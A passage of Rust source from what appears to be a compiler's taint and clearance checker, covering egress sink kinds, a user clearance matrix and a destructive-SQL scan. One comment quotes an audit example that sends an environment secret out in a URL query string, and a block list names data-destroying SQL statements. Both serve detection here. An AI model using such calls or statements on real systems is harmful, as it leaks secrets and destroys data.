/// clears nothing anywhere (ADR-0154 §2.1 — the exemption never
/// overrides quarantine).
pub struct ReadbackPair {
    /// The Source builtin the key may originate from.
    pub source: &'static str,
    /// The Sink builtin whose lookup-key position is exempted.
    pub sink: &'static str,
    /// The lookup-key argument position the exemption covers.
    pub key_arg: usize,
    /// The domain both ends share ("cron" | "mtree").
    pub domain: &'static str,
}

/// №951 (the threat-model row B6): the ADDRESS/QUERY family — builtins
/// classified `Role::Source` + `Label::Network` (they send a request to
/// produce their answer) whose arguments are an ENDPOINT or a query
/// string transmitted verbatim, not natural-language content.
///
/// Their arguments are an egress position and take the confidentiality
/// clearance (`sink_kind` "request" — the integrity axis is deliberately
/// not gated here; see `clearance_failure`). A secret interpolated into
/// one of these is the audit's pin B6:
/// `http_get("https://x/?k=" + env("KEY"))` passed `mlog check` on
/// v0.39.0 while the key rode out in the query string.
///
/// NOT in this table, with the reason: the CONTENT family of the same
/// registry class (`call_llm`, `call_claude`, `call_llm_schema`,
/// `llm_stream_open`/`_next`, `whisper_transcribe`, `tts_generate`,
/// `mcp_call`, `imap_*`, `cal_*`, `card_*`). Their arguments are prose or
/// structured payloads, and the confidentiality clearance there collides
/// with the literal-marker rule of ADR-0161 §3 — a prompt that merely
/// MENTIONS «private» or «confidential» would refuse. Their lane is the
/// `TAINT_INTERP` contour (the №449 prompt-egress chain), which reports
/// the flow without blocking the ordinary call.
///
/// The table exists because the registry has no direction PER ARGUMENT;
/// closing that is a change to the SSOT's shape and an owner decision
/// (recorded in ADR-0154 and the threat-model note). A new row needs the
/// same justification as a row here: the argument leaves verbatim and is
/// an address or a query, not content.
pub const REQUEST_EGRESS_NAMES: &[&str] = &[
    "http_get",             // arg 0 the URL, arg 1 the headers
    "http_download",        // arg 0 the URL
    "web_search",           // arg 0 the query — transmitted verbatim
    "geo_ip",               // arg 0 the address looked up
    "weather",              // arg 0 the location
    "weather_forecast",     // arg 0 the location
    "series_pull",          // arg 0 the source endpoint
    "vision_fetch_weights", // arg 0 the URL
    "video_fetch_weights",  // arg 0 the URL
];

pub const READBACK_PAIRS: &[ReadbackPair] = &[
    ReadbackPair {
        source: "cron_list",
        sink: "cron_remove",
        key_arg: 0,
        domain: "cron",
    },
    ReadbackPair {
        source: "mtree_retrieve",
        sink: "mtree_forget",
        key_arg: 0,
        domain: "mtree",
    },
    // №1058 (ZG-10, issue #2206, ADR-0234 §2.3, the owner decision D-2(a)):
    // the settle loop — the claim handles (the job_id lookup key + the
    // lease echo) return to the queue that issued them. Nothing persists
    // from the args (the lease must match the held claim or the loud
    // [JOB_ACK_STALE] refuses) and job_ack returns a Bool receipt — no
    // data channel through the args. The pg rung's db_private claim rows
    // feed the sanctioned driver cycle; the payload egress stays gated at
    // job_enqueue (sink_kind "memory") and at every real egress sink (the
    // read-back rows refuse there — the n51 shape on the jobs lane).
    // Poisoned clears nothing anywhere (the №729 site guard).
    ReadbackPair {
        source: "job_poll",
        sink: "job_ack",
        key_arg: 0,
        domain: "jobs",
    },
    ReadbackPair {
        source: "job_poll",
        sink: "job_ack",
        key_arg: 2,
        domain: "jobs",
    },
];

/// Clearance check for one sink argument. Returns the reason the
/// argument fails, if any.
/// №952: `pub(crate)` — the RUNTIME value-label lane calls this SAME
/// rule (`runtime_labels::runtime_sink_check`), so the static gate and
/// the runtime agree on the verdict by construction, not by parallel
/// copy.
#[allow(clippy::wildcard_enum_match_arm)] // the №325 clearance table — the sink-kind vocabulary is closed by the exhaustiveness pin (audit.rs)
pub(crate) fn clearance_failure(fn_name: &str, label: &Label) -> Option<&'static str> {
    // №335: the quarantine sink is the ONLY legal egress for a
    // poisoned value (unconditional audit event; №326 posture) —
    // exempt from every clearance class here. Every OTHER sink
    // still refuses poisoned below (quarantine absorbs them).
    if fn_name == "quarantine_write" {
        return None;
    }
    // Quarantine clears nothing, anywhere (ADR-0154 §2.1).
    if label.conf == crate::labels::Conf::Poisoned {
        return Some("poisoned");
    }
    match sink_kind(fn_name) {
        // Command execution: untrusted data must not drive it, and
        // secrets must never enter it.
        "exec" => {
            if label.integrity == crate::labels::Integrity::Untrusted {
                Some("untrusted-exec")
            } else if label.conf != crate::labels::Conf::Public {
                Some("secret-exec")
            } else {
                None
            }
        }
        // Media generation: №331 Phase-2 boundary — the marking
        // machinery (MEDIA_SYNTHETIC_UNMARKED, №320) owns it here.
        "media" => None,
        // №951 (the B6 family): the request side of a bidirectional
        // builtin is gated on CONFIDENTIALITY ONLY.
        //
        // Sending a secret out in a URL, a query or a prompt is a
        // leak — that is pin B6 and the whole `http_get("?k=" +
        // env(...))` family. Sending UNTRUSTED text out is not: the
        // integrity axis is about data coming IN and about data that
        // DECIDES something, and asking a model about the user's own
        // message is the language's primary use. Gating both axes
        // here — the first shape of this rule — refused
        // `call_llm(system, json_body().text)` in the repository's own
        // benchmark workload, which is not a leak but the intended
        // program. The integrity half of the LLM lane is owned by the
        // separate `TAINT_INTERP` contour (the №449 prompt-egress
        // chain), which reports it without blocking the ordinary call.
        "request" => {
            if label.conf != crate::labels::Conf::Public {
                Some("private-egress")
            } else {
                None
            }
        }
        // Voice egress requires a consent scope (Phase-2 sources, №335;
        // until then the scope is empty by default — loud by design).
        "voice" => {
            if label.consent.is_empty() {
                Some("voice-unconsented")
            } else {
                None
            }
        }
        // Irreversible DB writes with destructive literals are gated
        // regardless of label (grant algebra is Phase 3, №339).
        // NOTE: only schema-destroying forms (DROP/TRUNCATE) —
        // DELETE/ALTER are parameterized CRUD, gated by SQL_DYNAMIC.
        "db" => {
            if label.conf != crate::labels::Conf::Public {
                Some("private-db")
            } else {
                None
            }
        }
        // №1036 (ZG-5, ADR-0228 §2): the observability lane — the №951
        // delivery reasoning: logging the UNTRUSTED request data is the
        // lane's primary use; the confidential labels refuse (the log
        // files are the classic PII sink — the wave's core claim: the leak
        // becomes a compile failure). NO implicit redact: a labeled value
        // passes Public or refuses loudly — the silent masking would
        // launder the leak (ADR-0136 D2 explicit-only). The №1032 user
        // rows ride the same verdict via runtime_user_clearance.
        "log" => {
            if label.conf != crate::labels::Conf::Public {
                Some("private-egress")
            } else {
                None
            }
        }
        // №1035 (ZG-4, ADR-0227 §4): the WebSocket delivery lane — the
        // №951 request-side reasoning extended: delivering UNTRUSTED text
        // back to the chat peers is the lane's primary use (the echo), and
        // the integrity axis is for data that DECIDES something — exec
        // keeps its own untrusted gate (n49). The XSS class is the
        // client-rendering boundary; the redact middleware is the
        // operator's opt-in. The №1032 user-policy rows ride the same
        // verdict via runtime_user_clearance.
        "ws" => {
            if label.conf != crate::labels::Conf::Public {
                Some("private-egress")
            } else {
                None
            }
        }
        // Public-output and memory sinks also refuse UNTRUSTED data
        // (the HTML-injection and taint-persistence vocabularies —
        // the leak-suite classes; the general integrity gate is
        // №327, these two special cases start here). Everything else:
        // confidentiality clearance (public only); network sinks
        // additionally refuse untrusted data (UNTRUSTED_EGRESS_*).
        _ => {
            let kind = sink_kind(fn_name);
            if label.conf != crate::labels::Conf::Public {
                Some("private-egress")
            } else if label.integrity == crate::labels::Integrity::Untrusted
                // №391 bridge: "vcs" joins the integrity-gated kinds —
                // an untrusted URL must not drive git_push (the
                // systematization of the point rules; the class stays
                // UNTRUSTED_EGRESS_NETWORK, the leak-suite vocabulary).
                // №1025 (пакет M1-5, внешний аудит «Проба» 28.11.2026,
                // уточнение механики прогона 18.11): "file" joins the
                // integrity-gated kinds — the compile-time clearance
                // table covered write_file ONLY on the confidentiality
                // axis, so unsanitized delivery output (exec/http_get)
                // landed in files with no refusal (the p10/p15/p16
                // BYPASS probes). The file is a DURABLE store — the
                // memory-kind vocabulary (TAINT_PERSISTENCE in
                // audit.rs) with the SAME threshold name
                // ("untrusted-egress") as the output family; the
                // sanitizers (escape/redact) restore integrity the
                // same way, the trusted-content writes stay legal.
                && matches!(kind, "network" | "vcs" | "output" | "memory" | "file")
            {
                Some("untrusted-egress")
            } else {
                None
            }
        }
    }
}

pub(crate) fn sink_kind(name: &str) -> &'static str {
    // №331 boundary (loud): media GENERATION sinks (vision_*/video_*)
    // produce synthetic content — their egress is gated by the
    // marking machinery (MEDIA_SYNTHETIC_UNMARKED, №320) and their
    // label-side gating is Phase 2; they are outside №325.
    if name.starts_with("vision_") || name.starts_with("video_") || name == "tts_synthesize" {
        return "media";
    }
    match name {
        "exec" | "exec_argv" => "exec",
        "git_push" => "vcs",
        "tts_send" => "voice",
        "db_execute" => "db",
        // №1040 (ZG-9, ADR-0231 §2): the streaming POST — the network
        // lane (the http_post twin; the №1032 rows judge the user
        // dimension; the fixed lanes keep the SSRF posture).
        "http_post_stream_open" | "http_post_stream_next" | "http_post_stream_close" => "network",
        // №1036 (ZG-5, ADR-0228 §2): the telemetry lane — its own kind: the
        // confidentiality-only gate (see clearance_failure; the "ws" shape).
        "log_info" | "log_warn" | "log_error" | "metric_counter" | "metric_histogram"
        | "trace_span" => "log",
        // №1035 (ZG-4, ADR-0227 §4): the WebSocket delivery lane — its
        // own kind: the confidentiality-only gate (see clearance_failure).
        "ws_send" | "ws_broadcast" => "ws",
        // №1037 (ZG-6, ADR-0229 §2): the durable enqueue is a PERSISTENCE
        // lane — the "memory" kind (the taint-persistence vocabulary): the
        // confidential labels and the UNTRUSTED integrity refuse; the
        // payload stored beyond the process must be clean.
        "job_enqueue" => "memory",
        "print"
        | "respond"
        | "respond_html"
        | "respond_html_status"
        | "respond_html_doc"
        | "html_response" => "output",
        "write_file" | "append_file" | "delete_file" => "file",
        // Persistent memory writes: untrusted data must not persist
        // (the TAINT_PERSISTENCE vocabulary; №266 statement forms are
        // covered separately).
        "memorize" | "mem_set" | "mtree_store" | "kv_set" => "memory",
        // №331 (ADR-0162): the sanctioned media materialization sink
        // is FILE egress — private-labelled handles fail the
        // default clearance (`private-egress`) at compile time; the
        // runtime backstop (MEDIA_SEALED_EGRESS) refuses non-public
        // entries even if the static layer was bypassed.
        "media_save" => "file",
        // №951 (the B6 family): the REQUEST side of a bidirectional
        // builtin — a `Role::Source` classified `Label::Network`
        // sends data out to produce its answer. Its own kind, because
        // the clearance differs from a network SINK's by one axis
        // (see `clearance_failure`).
        n if REQUEST_EGRESS_NAMES.contains(&n) => "request",
        _ => "network",
    }
}

// ── №1032 (ZG-1, gh#2137): the user-clearance matrix ────────────────────
//
// The user-declared confidentiality labels (`label X`) and the per-sink
// policy rows (`policy { sink S ...; }`) form the program-level clearance
// matrix. The algebra lives on the Label::user dimension (labels.rs):
// join = union, meet = intersection, empty = bottom. THIS module owns the
// DECISION: the validated facts (ranks + rows), the static verdict, the
// loud declaration validation, and the runtime facts the twins read.
//
// Semantics (the ADR pins them):
// - `denies L` — a value carrying user label L refuses at the sink with
//   the loud `[CLEARANCE] L -> sink` verdict; the fixed taxonomy above is
//   untouched (additive).
// - `allows L(mod)?` — the CLOSED posture: only the listed user labels
//   flow; anything else carrying a user label refuses. The optional
//   `(mod)` transform word is RECORDED in the refusal message; enforcing
//   the transform itself lands with №1033 (label-preserving decrypt) —
//   the foundation states it, it does not yet verify it (honest scope).
// - `requires C` — the sink demands a user clearance at least C; the
//   user labels form a DECLARATION-ORDER lattice (`label A` before
//   `label B` ranks A < B): the check passes iff the value carries a
//   label ranked >= C. A value with no user labels has no clearance and
//   refuses at a requires-row sink.
// - `unless grant(G)` — the deny is RUNTIME-enforced (a ledger state is
//   not statically provable): the static lane skips exactly that entry
//   (fail-open ONLY for the grant-covered deny); the runtime twin closes
//   it against the ADR-0155 ledger (lookup_active_covering, fail-closed).
pub const CODE_USER_CLEARANCE: &str = "USER_CLEARANCE";
pub(crate) const REASON_USER_CLEARANCE: &str = "user-clearance";
/// №1059 (ZG-2, issue #2207, ADR-0233): the RESERVED user word the
/// metric-read results carry (`metric_get`/`metric_list`, the process
/// perimeter data). The word is always in scope — a program may declare
/// `label internal` to rank it against its own words (undeclared it
/// ranks BELOW every declared word: `have = 0`), and a public sink takes
/// such a value only through an explicit №1032 release row
/// (`requires internal` / `allows internal`) — the verdict rides the
/// EXISTING user-clearance family (no new check_id; §12.4).
pub const RESERVED_INTERNAL_LABEL: &str = "internal";

/// №1119 (issue #2330, ADR-0240 §3): the second reserved user word —
/// `sealed` rides every string loaded from under the seal-set (the
/// gate declarations' holdout paths; the install seam is
/// `seal_set::install_seal_paths`, the harvest from the gate-decl
/// syntax is №1126). Unlike `internal`, NO release row exists: the
/// seal is the EVALUATOR's capability — the gate reads the holdout,
/// the program never re-uses its content (the sink/memory/training
/// refusals carry the word in the message; the release-free route is
/// the derived-decision form). The word rides the EXISTING №1032
/// fourth dimension — no new label axis (the naryad pin).
pub const RESERVED_SEALED_LABEL: &str = "sealed";
/// №1059: the static reason of the constant-name rule — the journal
/// name argument of the telemetry builtins must be a literal or a public
/// value (the name rides the stderr journal verbatim, ADR-0228). The
/// audit maps it to its own Category-A check_id (TELEMETRY_NAME_TAINT —
/// the additive family, the №1032 posture: no profile downgrades it).
pub(crate) const REASON_TELEMETRY_NAME_TAINT: &str = "telemetry-name-taint";

/// №1059: does the program's №1032 matrix RELEASE the reserved
/// `internal` word at this sink — an explicit `requires internal` /
/// `allows internal` row. The release row is the ONLY route a
/// metric-read value (№1059, ADR-0233) takes to a public sink; the
/// matrix-less programs never release (the conservative default).
pub(crate) fn internal_word_released(rows: Option<&Vec<crate::ast::PolicyRule>>) -> bool {
    rows.map(|rr| {
        rr.iter().any(|r| {
            r.requires.as_deref() == Some(RESERVED_INTERNAL_LABEL)
                || r.allows.iter().any(|(n, _)| n == RESERVED_INTERNAL_LABEL)
        })
    })
    .unwrap_or(false)
}
/// №1033 (the red-team pass 02.12): the flow output terminator IS the
/// print channel — ONE spelling for both lanes (the tw-vm-dup-names gate
/// counts the duplicated builtin-name literals; the shared constant keeps
/// the count at zero).
pub(crate) const FLOW_OUTPUT_SINK: &str = "print";

/// The validated program-level user-clearance facts (№1032).
pub struct UserMatrix {
    /// Declaration-order ranks of the user labels (`label A` first -> 0).
    pub ranks: BTreeMap<String, usize>,
    /// The policy rows keyed by the sink builtin name, in order.
    pub rows: BTreeMap<String, Vec<crate::ast::PolicyRule>>,
}

impl UserMatrix {
    /// True when the program declares no policy rows (the additive
    /// default: no user dimension gating anywhere).
    pub fn is_empty(&self) -> bool {
        self.rows.is_empty()
    }
}

/// Build the matrix from the declarations (the validated view — the loud
/// word validation runs separately via
/// [`user_clearance_declaration_errors`]).
// ── №1034 (issue #2139, ADR-0225): the pg schema context ────────────
/// The compile-time twin of the runtime slot (builtins/pg.rs): the
/// pg_connect schema literals of ONE program (column → declared №1032
/// label word) plus the declared vocabulary. Self-contained per
/// invocation — `install_pg_schemas` OVERWRITES on every check/audit
/// entry (the seed_render_raw contract; the parallel lane stays
/// thread-local, so concurrent program analyses cannot cross-read).
#[derive(Default)]
pub(crate) struct PgSchemaCtx {
    pub columns: BTreeMap<String, String>,
    pub declared: std::collections::BTreeSet<String>,
    /// №1058 (ZG-10, issue #2206, ADR-0234): the jobs rung is pg — the
    /// EXPLICIT `mlogserver { jobs_backend: "pg" }` declaration. The
    /// jobs read-back rows (job_poll/job_list/job_reap) join the db_private
    /// row posture (the №1034 whole-value fail-closed form) ONLY on this
    /// rung; the KV rung keeps the historical bottom-through (the naryad
    /// is NOT breaking).
    pub jobs_pg: bool,
}

thread_local! {
    static PG_SCHEMA_CTX: std::cell::RefCell<Option<PgSchemaCtx>> =
        const { std::cell::RefCell::new(None) };
}

/// The schema facts of one program: the vocabulary of the `label X`
/// declarations + the pg_connect schema literals found in the pattern /
/// test / server-route bodies and the flow sources.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: the residual declarations carry no body that hosts a pg_connect call (ADR-0225 §schema — the ledger note)
pub(crate) fn pg_schema_ctx_of(declarations: &[Declaration]) -> PgSchemaCtx {
    let mut ctx = PgSchemaCtx::default();
    for d in declarations {
        if let Declaration::Label(l) = d {
            ctx.declared.insert(l.name.clone());
        }
    }
    for d in declarations {
        match d {
            Declaration::Pattern(p) => pg_walk_stmts(&p.body, &mut ctx),
            Declaration::Test(t) => pg_walk_stmts(&t.body, &mut ctx),
            Declaration::Flow(f) => pg_walk_expr(&f.source, &mut ctx),
            Declaration::MlogServer(srv) => {
                // №1058: the explicit jobs rung fact for the read-back row
                // posture (the closed-dict value was validated at parse).
                ctx.jobs_pg = srv.jobs_backend.as_deref() == Some("pg");
                for r in &srv.routes {
                    pg_walk_stmts(&r.body, &mut ctx);
                }
                // №1035 (ADR-0227): the WS handler bodies join the walk.
                for body in srv.ws_bodies() {
                    pg_walk_stmts(body, &mut ctx);
                }
            }
            // №532 tail: the residual declarations carry no body shapes
            // that host a pg_connect call (the label/policy rows are
            // read above; the entity initializers are Phase-3 scope —
            // the ledger note lives in ADR-0225 §schema).
            _ => {}
        }
    }
    ctx
}

/// Install the program's pg schema facts for the label inference
/// (check_program + audit_category_a — the two compile entries).
pub(crate) fn install_pg_schemas(declarations: &[Declaration]) {
    let ctx = pg_schema_ctx_of(declarations);
    PG_SCHEMA_CTX.with(|c| *c.borrow_mut() = Some(ctx));
}

/// The №1034 row-label bridge — the label of the pg_query/pg_query_one
/// RESULT: conf = db_private (Private — the whole-value fail-closed
/// posture), user = the JOIN of the schema-bound declared words (the row
/// is at least as labeled as its most-labeled column). No pg facts
/// installed (a program without pg_connect) → bottom-through: the calls
/// label as unknown calls did before (no behavior change off the lane).
pub(crate) fn pg_row_flow_label(fn_name: &str) -> Option<crate::labels::Label> {
    // №1058 (ZG-10, ADR-0234): the jobs READ-BACK rows (the pg rung only)
    // join the same row posture — the claim/list/sweep results come from
    // the declared shared table, so the whole-value fail-closed label
    // applies (the n51 shape on the jobs lane). The job_enqueue handle is
    // NOT a row read (a write receipt) — the KV and the pg rungs type it
    // alike, keeping the one-battery contract honest.
    let row_lane = matches!(fn_name, "pg_query" | "pg_query_one");
    let jobs_read_lane = matches!(fn_name, "job_poll" | "job_list" | "job_reap");
    if !row_lane && !jobs_read_lane {
        return None;
    }
    PG_SCHEMA_CTX.with(|c| {
        let ctx = c.borrow();
        let ctx = ctx.as_ref()?;
        // The jobs read lane gates on the EXPLICIT pg rung declaration —
        // a program without it (the KV rung) labels as before.
        if jobs_read_lane && !ctx.jobs_pg {
            return None;
        }
        let mut user = std::collections::BTreeSet::new();
        for w in ctx.columns.values() {
            if ctx.declared.contains(w) {
                user.insert(w.clone());
            }
        }
        Some(crate::labels::Label {
            conf: crate::labels::Conf::Private,
            user,
            ..crate::labels::Label::default()
        })
    })
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: the residual statement forms carry no new expression positions (the ledger note: ADR-0225 §schema)
fn pg_walk_stmts(stmts: &[Statement], ctx: &mut PgSchemaCtx) {
    for st in stmts {
        match st {
            Statement::LetBinding { value, .. } => pg_walk_expr(value, ctx),
            Statement::Assign { value, .. } => pg_walk_expr(value, ctx),
            Statement::ExprStmt { expr, .. } => pg_walk_expr(expr, ctx),
            Statement::Return { value, .. } => pg_walk_expr(value, ctx),
            Statement::Each { iterable, body, .. } => {
                pg_walk_expr(iterable, ctx);
                pg_walk_stmts(body, ctx);
            }
            Statement::EachWithIndex { iterable, body, .. } => {
                pg_walk_expr(iterable, ctx);
                pg_walk_stmts(body, ctx);
            }
            Statement::While { body, .. } => pg_walk_stmts(body, ctx),
            Statement::IfElseBlock {
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                pg_walk_stmts(then_body, ctx);
                for (_, body) in else_ifs {
                    pg_walk_stmts(body, ctx);
                }
                if let Some(body) = else_body {
                    pg_walk_stmts(body, ctx);
                }
            }
            Statement::IfThen { body, .. } => pg_walk_stmts(body, ctx),
            Statement::Memorize(m) => pg_walk_expr(&m.value, ctx),
            Statement::Forget(f) => pg_walk_expr(&f.query, ctx),
            Statement::Relate(r) => {
                pg_walk_expr(&r.from, ctx);
                pg_walk_expr(&r.to, ctx);
            }
            _ => {}
        }
    }
}

#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: the residual expression forms are literals/idents (no call positions)
fn pg_walk_expr(expr: &Expr, ctx: &mut PgSchemaCtx) {
    match expr {
        Expr::FnCall { name, args, .. } => {
            if name == "pg_connect" {
                // The schema literal: flat { column: "label" } — the
                // compile-time mirror of parse_schema_arg (pg.rs).
                if let Some(Expr::StructLit { fields, .. }) = args.get(1) {
                    for (col, v) in fields {
                        if let Expr::StringLit { value, .. } = v {
                            ctx.columns.insert(col.clone(), value.clone());
                        }
                    }
                }
            }
            for a in args {
                pg_walk_expr(a, ctx);
            }
        }
        Expr::FieldAccess { object, .. } => pg_walk_expr(object, ctx),
        Expr::IndexAccess { object, index, .. } => {
            pg_walk_expr(object, ctx);
            pg_walk_expr(index, ctx);
        }
        Expr::BinaryOp { left, right, .. } => {
            pg_walk_expr(left, ctx);
            pg_walk_expr(right, ctx);
        }
        Expr::List { items, .. } => {
            for i in items {
                pg_walk_expr(i, ctx);
            }
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            pg_walk_expr(condition, ctx);
            pg_walk_expr(then_branch, ctx);
            pg_walk_expr(else_branch, ctx);
        }
        _ => {}
    }
}

#[allow(clippy::wildcard_enum_match_arm)]
// №532 tail: the facts walk reads Label/Policy only — every other declaration kind contributes no vocabulary row by construction (docs/wildcard-tail-ledger.md)
pub fn user_matrix_of(declarations: &[Declaration]) -> UserMatrix {
    let mut ranks: BTreeMap<String, usize> = BTreeMap::new();
    let mut rows: BTreeMap<String, Vec<crate::ast::PolicyRule>> = BTreeMap::new();
    for d in declarations {
        match d {
            Declaration::Label(l) => {
                let next = ranks.len();
                ranks.entry(l.name.clone()).or_insert(next);
            }
            Declaration::Policy(p) => {
                for r in &p.rules {
                    rows.entry(r.sink.clone()).or_default().push(r.clone());
                }
            }
            _ => {}
        }
    }
    UserMatrix { ranks, rows }
}

/// The STATIC user-dimension verdict for one sink's rule set: the loud
/// `[CLEARANCE] <label> -> <sink>` message, or None. Grant-covered deny
/// entries are skipped here (runtime-enforced — see the module comment).
pub fn user_clearance_failure(
    rules: &[crate::ast::PolicyRule],
    label: &Label,
    ranks: &BTreeMap<String, usize>,
) -> Option<String> {
    for row in rules {
        if let Some(c) = &row.requires {
            let need = ranks.get(c).copied().unwrap_or(0);
            let have = label
                .user
                .iter()
                .map(|l| ranks.get(l).copied().unwrap_or(0))
                .max()
                .unwrap_or(0);
            if label.user.is_empty() || have < need {
                return Some(format!(
                    "[CLEARANCE] {} -> {} (the sink requires clearance '{}' — the value carries {})",
                    c,
                    row.sink,
                    c,
                    if label.user.is_empty() {
                        "no user label".to_string()
                    } else {
                        format!(
                            "user({}) — max rank {} < {}",
                            label.user.iter().cloned().collect::<Vec<_>>().join(", "),
                            have, need
                        )
                    }
                ));
            }
        }
        if !row.allows.is_empty() {
            let listed: Vec<String> = row
                .allows
                .iter()
                .map(|(n, m)| match m {
                    Some(m) => format!("{}({})", n, m),
                    None => n.clone(),
                })
                .collect();
            for l in &label.user {
                let allowed = row.allows.iter().any(|(n, _)| n == l);
                if !allowed {
                    return Some(format!(
                        "[CLEARANCE] {} -> {} (the policy allows only user({}))",
                        l,
                        row.sink,
                        listed.join(", ")
                    ));
                }
            }
        }
        for l in &row.denies {
            if label.user.contains(l) && row.unless_grant.is_none() {
                return Some(format!("[CLEARANCE] {} -> {}", l, row.sink));
            }
        }
    }
    None
}

/// The loud declaration validation (№1032): duplicate `label X`, a policy
/// row naming an undeclared label, a policy row naming an unknown sink
/// (the classification is the SSOT — a typo like `respon` must never
/// silently become an ungated row). Wired as a blocking compile gate and
/// an audit finding family.
pub fn user_clearance_declaration_errors(declarations: &[Declaration]) -> Vec<SpannedError> {
    let mut errors: Vec<SpannedError> = Vec::new();
    let mut ranks: BTreeMap<String, Span> = BTreeMap::new();
    for d in declarations {
        if let Declaration::Label(l) = d {
            if let Some(first) = ranks.get(&l.name) {
                errors.push(SpannedError {
                    message: format!(
                        "[USER_CLEARANCE] duplicate label declaration '{}' (first declared at line {})",
                        l.name, first.start_line
                    ),
                    span: l.span.clone(),
                    kind: crate::semantic::SemanticErrorKind::UserClearance,
                });
            } else {
                ranks.insert(l.name.clone(), l.span.clone());
            }
        }
    }
    for d in declarations {
        if let Declaration::Policy(p) = d {
            for r in &p.rules {
                let gated = matches!(
                    classify(&r.sink).map(|c| c.role),
                    Some(crate::builtins_classification::Role::Sink)
                ) || crate::semantic::REQUEST_EGRESS_NAMES.contains(&r.sink.as_str());
                if !gated {
                    errors.push(SpannedError {
                        message: format!(
                            "[USER_CLEARANCE] policy row names '{}' which is not a classified sink                              (the №316 classification is the SSOT)",
                            r.sink
                        ),
                        span: r.span.clone(),
                        kind: crate::semantic::SemanticErrorKind::UserClearance,
                    });
                }
                let mut words: Vec<&String> = Vec::new();
                if let Some(c) = &r.requires {
                    words.push(c);
                }
                for (n, _) in &r.allows {
                    words.push(n);
                }
                for n in &r.denies {
                    words.push(n);
                }
                for w in words {
                    // №1059: the reserved `internal` word is ALWAYS in
                    // scope — a release row (`requires internal`) never
                    // needs its own `label internal` declaration (the
                    // declaration only RANKS it against the program's own
                    // words).
                    if w == RESERVED_INTERNAL_LABEL {
                        continue;
                    }
                    if !ranks.contains_key(w) {
                        errors.push(SpannedError {
                            message: format!(
                                "[USER_CLEARANCE] policy row for '{}' names label '{}' which no                                  `label` declaration declares (a typo can never silently mean \
                                 \"no label\")",
                                r.sink, w
                            ),
                            span: r.span.clone(),
                            kind: crate::semantic::SemanticErrorKind::UserClearance,
                        });
                    }
                }
            }
        }
    }
    errors
}

/// The annotation parser WITH the program's declared user-label
/// vocabulary (the load-time snapshot; empty before any program loads —
/// the static-table words keep parsing, a user word outside the
/// vocabulary stays the loud UnknownWord error).
pub(crate) fn parse_label_ann(raw: &str) -> Result<Label, crate::labels::LabelParseError> {
    Label::parse_with_users(raw, &crate::runtime_labels::user_vocab())
}

// ── №1056 (red-team, issue #2204): the POSITION-UNIFORM CONTENT gate ──
// One vocabulary, one scan shape, every expression position. The SSOT
// list below is the №1034 superset the runtime twin's grant algebra
// meters (grants.rs::extract_destructive_ops) plus the DROP-<object>
// superset; the query read lane (№1055) and the db/pg write lanes share
// it verbatim.

/// The destructive-SQL vocabulary every CONTENT lane gates on.
const DESTRUCTIVE_SQL_VOCAB: [&str; 6] = [
    "drop table",
    "drop database",
    "drop index",
    "truncate",
    "delete from",
    "alter table",
];

/// Whether a SQL statement string carries a destructive operation AFTER
/// the №1057 scanner normalization (whitespace/comment obfuscation does
/// not save the hit — the SSOT normalizer runs inside).
fn destructive_sql_hit(value: &str) -> bool {
    DESTRUCTIVE_SQL_VOCAB
        .iter()
        .any(|w| crate::grants::normalize_sql_for_scan(&value.to_lowercase()).contains(w))
}

/// The top-level walk (№1056): every call site in an entity initializer,
/// a flow source or a flow branch condition gets the same CONTENT scan
/// the pattern bodies get. A top-level initializer value is a pure
/// expression shape — the statement bodies (BlockIfElse/MatchExpr arms)
/// belong to the pattern lane's own walker, which covers them where the
/// grammar allows them.
fn walk_top_level_content(expr: &Expr, container: &str, violations: &mut Vec<SinkViolation>) {
    match expr {
        Expr::FnCall {
            name, args, span, ..
        } => {
            destructive_sql_call_violations(name, args, container, span, violations);
            for a in args {
                walk_top_level_content(a, container, violations);
            }
        }
        Expr::QualifiedCall { args, .. } => {
            for a in args {
                walk_top_level_content(a, container, violations);
            }
        }
        Expr::FieldAccess { object, .. }
        | Expr::IndexAccess { object, .. }
        | Expr::Try { expr: object, .. }
        | Expr::ProvBind { inner: object, .. } => {
            walk_top_level_content(object, container, violations);
        }
        Expr::BinaryOp { left, right, .. } => {
            walk_top_level_content(left, container, violations);
            walk_top_level_content(right, container, violations);
        }
        Expr::IfElse {
            condition,
            then_branch,
            else_branch,
            ..
        } => {
            walk_top_level_content(condition, container, violations);
            walk_top_level_content(then_branch, container, violations);
            walk_top_level_content(else_branch, container, violations);
        }
        Expr::List { items, .. } => {
            for it in items {
                walk_top_level_content(it, container, violations);
            }
        }
        Expr::StructLit { fields, .. } => {
            for v in fields.values() {
                walk_top_level_content(v, container, violations);
            }
        }
        Expr::BlockIfElse { condition, .. } => {
            walk_top_level_content(condition, container, violations);
        }
        Expr::MatchExpr { scrutinee, .. } => {
            walk_top_level_content(scrutinee, container, violations);
        }
        // №1056: the leaf variants are enumerated EXPLICITLY (the
        // wildcard ratchet, docs/wildcard-tail-ledger.md): a future Expr
        // variant must either join the walk or fail the compile — the
        // scan never silently skips new shapes.
        Expr::StringLit { .. }
        | Expr::FloatLit { .. }
        | Expr::BoolLit { .. }
        | Expr::Ident { .. }
        | Expr::HandleSource { .. } => {}
    }
}

/// The per-call CONTENT check for the top-level walk: `query` (the read
/// lane), the db/pg write lanes and the pg_txn list lane — the same
/// classes the pattern lane's is_sink block fires, with the declaration
/// container and the call's span.
fn destructive_sql_call_violations(
    name: &str,
    args: &[Expr],
    container: &str,
    expr_span: &Span,
    violations: &mut Vec<SinkViolation>,
) {
    let mut push = |arg_index: usize| {
        violations.push(SinkViolation {
            container: container.to_string(),
            fn_name: name.to_string(),
            arg_index,
            span: expr_span.clone(),
            label: Label::bottom(),
            reason: "irreversible-content",
            annotation: None,
        });
    };
    if name == "query" {
        if let Some(Expr::StringLit { value, .. }) = args.first() {
            if destructive_sql_hit(value) {
                push(0);
            }
        }
    }
    if matches!(name, "db_execute" | "pg_exec" | "pg_exec_with_grant") {
        for (i, a) in args.iter().enumerate() {
            if let Expr::StringLit { value, .. } = a {
                if destructive_sql_hit(value) {
                    push(i);
                }
            }
        }
    }
    if name == "pg_txn" {
        for (i, a) in args.iter().enumerate() {
            if let Expr::List { items, .. } = a {
                if items.iter().any(
                    |it| matches!(it, Expr::StringLit { value, .. } if destructive_sql_hit(value)),
                ) {
